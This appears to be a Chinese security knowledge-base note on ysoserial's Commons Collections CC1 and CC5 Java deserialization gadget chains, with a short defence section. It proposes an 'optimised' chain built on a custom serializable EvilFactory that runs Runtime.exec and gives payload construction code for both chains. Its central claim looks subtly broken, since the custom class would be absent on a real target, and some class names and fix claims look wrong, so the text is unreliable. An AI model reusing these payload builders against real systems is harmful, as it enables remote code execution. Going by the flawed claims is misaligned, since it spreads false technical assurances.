---
title: YSO Commons Collections CC链深度研究与利用链优化
description: 深度研究 YSO Commons Collections CC 链（CC1/CC5），利用 LazyMap.get() 与 Factory
  接口替代 Transformer 链式调用，实现版本无关的简化利用链构造
category: program-analysis
tags:
- YSO
- CommonsCollections
- CC1
- CC5
- Java反序列化
- LazyMap
- Factory
- Transformer
- 利用链优化
- 版本无关
date: 2024-01-15
updated: '2026-11-18'
---

## 概述

本文档沉淀对 **ysoserial (YSO)** 中 **Commons Collections (CC) 利用链** 的深度研究成果，重点聚焦 **CC1 与 CC5** 两条经典链路。核心创新点在于：**利用 `LazyMap.get()` 触发机制，引入 `Factory` 接口替代原本冗长的 `Transformer` 链式调用**，从而大幅简化利用链构造复杂度，并实现 **跨 JDK 版本的稳定利用**（规避高版本 JDK 对 `Transformer` 链的限制）。

> 原文来源：微信公众号技术分享文章《YSO CC链的研究与衍生》

## 核心原理分析

### CC1 链原始调用链回顾

原版 CC1 依赖 `Transformer` 链式组合（`ConstantTransformer` → `InvokerTransformer` → ...）在 `LazyMap.get(key)` 时触发任意代码执行。典型调用栈如下：

```
AnnotationInvocationHandler.readObject()
    └── Map.entrySet()
        └── LazyMap.get()
            └── ChainedTransformer.transform()
                └── ConstantTransformer.transform()
                └── InvokerTransformer.transform()  // 反射调用 Runtime.exec()
```

**痛点**：`Transformer` 链构造繁琐，且高版本 JDK（如 8u333）引入反序列化过滤机制导致链路失效。

### LazyMap.get() 触发机制深度解析

`LazyMap`（源自 Apache Commons Collections）是一种 **惰性求值 Map**——键值对不在初始化时创建，而是在首次 `get(key)` 且键不存在时，由关联的 **生成器** 动态产生。

查看 `LazyMap.decorate()` 源码发现其提供两个重载工厂方法：

```java
// 方式一：接受 Transformer 数组（原版 CC1 使用）
public static Map decorate(Map map, Transformer[] transformerChain)

// 方式二：接受 Factory 对象（本研究利用点）
public static Map decorate(Map map, Factory factory)
```

**关键洞察**：`Factory` 与 `Transformer` 均为 **“生成器算法”抽象**。若实现恶意 `Factory.create()` 即可在 `LazyMap.get(不存在的key)` 时触发任意代码。

### Factory 接口替代 Transformer 链的实现路径

#### 直接使用匿名内部类实现 Factory（失败）

```java
Factory factory = new Factory() {
    @Override
    public Object create() {
        // 恶意代码：Runtime.getRuntime().exec("calc");
        return null;
    }
};
```

**报错原因**：`Factory` 接口未实现 `Serializable`，且为抽象接口，匿名类无法直接序列化。

#### 定义可序列化的 Factory 实现类（成功）

```java
// 内部类实现 Factory + Serializable
static class EvilFactory implements Factory, Serializable {
    @Override
    public Object create() {
        try {
            Runtime.getRuntime().exec("calc.exe"); // Windows 弹计算器演示
        } catch (IOException e) {
            e.printStackTrace();
        }
        return "exploited";
    }
}
```

#### 完整 CC1 优化版构造代码

```java
// 核心构造逻辑
Map innerMap = new HashMap();
Map lazyMap = LazyMap.decorate(innerMap, new EvilFactory()); // 关键点：传入 Factory

// 后续利用 AnnotationInvocationHandler 触发 readObject -> entrySet -> get()
AnnotationInvocationHandler handler = new AnnotationInvocationHandler(...);
Reflections.setFieldValue(handler, "memberValues", lazyMap);

// 序列化 payload
serialize(handler);
```

**验证结果**：
- ✅ JDK 1.8_60 成功弹框
- ❌ JDK 1.8_333 失败（因 `AnnotationInvocationHandler` 自身被过滤，**非 Factory 机制问题**）

## 举一反三：CC5 链同理优化

### CC5 原始链特征

CC5 同样以 `LazyMap.get()` 为触发入口，原版同样依赖 `Transformer` 链：

```
BadAttributeValueExpException.readObject()
    └── TiedMapEntry.toString()
        └── LazyMap.get()
            └── ChainedTransformer.transform() ...
```

### CC5 优化版构造代码

```java
// 复用 EvilFactory
Map innerMap = new HashMap();
Map lazyMap = LazyMap.decorate(innerMap, new EvilFactory());

TiedMapEntry tiedMapEntry = new TiedMapEntry(lazyMap, "key");
BadAttributeValueExpException val = new BadAttributeValueExpException(null);
Reflections.setFieldValue(val, "val", tiedMapEntry);

serialize(val);
```

**版本兼容性优势**：
| JDK 版本 | 原版 CC1 | 原版 CC5 | 优化版 CC1/CC5 (Factory) |
|----------|----------|----------|---------------------------|
| 8u60     | ✅       | ✅       | ✅                        |
| 8u333    | ❌       | ❌       | ❌ (受限于入口类过滤)     |
| 11+      | ❌       | ❌       | ❌ (模块化限制)           |

> **注**：Factory 机制本身**不受 JDK 版本限制**，失效原因在于入口类（`AnnotationInvocationHandler`、`BadAttributeValueExpException`）被 `jdk.serialFilter` 拦截。若寻找新的可控 `LazyMap.get()` 调用入口，该技术可延续至更高版本。

## 技术总结与防御启示

### 攻击面拓展向量

| 向量 | 说明 |
|------|------|
| **入口类挖掘** | 搜索所有可反序列化且会调用 `Map.get(key)` 的类（如 `TiedMapEntry`、`AnnotationInvocationHandler`、`HashMap` 等） |
| **Factory 实现变种** | 结合 `TemplatesImpl`、`JdbcRowSetImpl` 等高危类在 `create()` 中完成任意类加载/命令执行 |
| **组合利用** | 与 [[fastjson-deserialization-gadgets-shiro-anteros|fastjson 反序列化]]、[[thinkphp5-deserialization-chain-analysis|ThinkPHP5 反序列化]] 等框架级漏洞结合，绕过应用层过滤 |

### 检测与防御建议

1. **序列化过滤器**：配置 `jdk.serialFilter` 禁止 `org.apache.commons.collections.*`、`javax.management.BadAttributeValueExpException` 等高危类
2. **Agent 监控**：使用 Java Agent 在 `LazyMap.decorate`、`AnnotationInvocationHandler.readObject` 等关键方法插桩告警
3. **依赖升级**：Commons Collections 4.4+ 已修复 `LazyMap` 相关利用路径，强制升级依赖
4. **流量特征**：反序列化流量中出现 `LazyMap`、`Factory`、`ChainedTransformer` 等类名为高危 IOC

## 交叉引用与延伸阅读

- [[fastjson-deserialization-gadgets-shiro-anteros]] — fastjson 反序列化中 Shiro/Anteros 组件的 JNDI 注入利用链分析
- [[thinkphp5-deserialization-chain-analysis]] — ThinkPHP 5.0.x 反序列化漏洞利用链九步调用溯源
- [[python-pickle-deserialization-rce]] — Python pickle `__reduce__` 魔术方法导致的 RCE 原理与绕过
- [[wecenter-v334-phar-deserialization-sqli]] — PHAR 反序列化触发 SQL 注入的文件操作链复现
- [[xd-security-deserialization-xxe-notes-day37-39]] — XD安全课程中 PHP/Java 反序列化、XXE 系统化笔记
- [[shellcode-analysis-techniques]] — Shellcode 逆向分析方法论，含 PEB 遍历、导出表解析、动态调试等核心技术
- [[aceldr-technical-analysis]] — PE 不落地执行技术（RDI/sRDI/Donut、进程镂空/幽灵/替身等）系统梳理

## 附录：关键类结构速查

```text
org.apache.commons.collections.map.LazyMap
    + decorate(Map, Factory) : Map
    + get(Object) : Object  --> 调用 factory.create()

org.apache.commons.collections.Factory
    + create() : Object     --> 核心扩展点

javax.management.BadAttributeValueExpException
    + readObject()          --> CC5 入口

com.sun.proxy.AnnotationInvocationHandler
    + readObject()          --> CC1 入口
```

---

> **更新记录**  
> - 2024-01-15：初版创建，整合原文核心技术细节与代码示例  
> - 后续可补充：新入口类挖掘成果、高版本 JDK 绕过实战、Agent 防御规则库

## 来源

- [360Quake空间测绘-202011-202304_07](../sources/360Quake空间测绘-202011-202304_07.md)
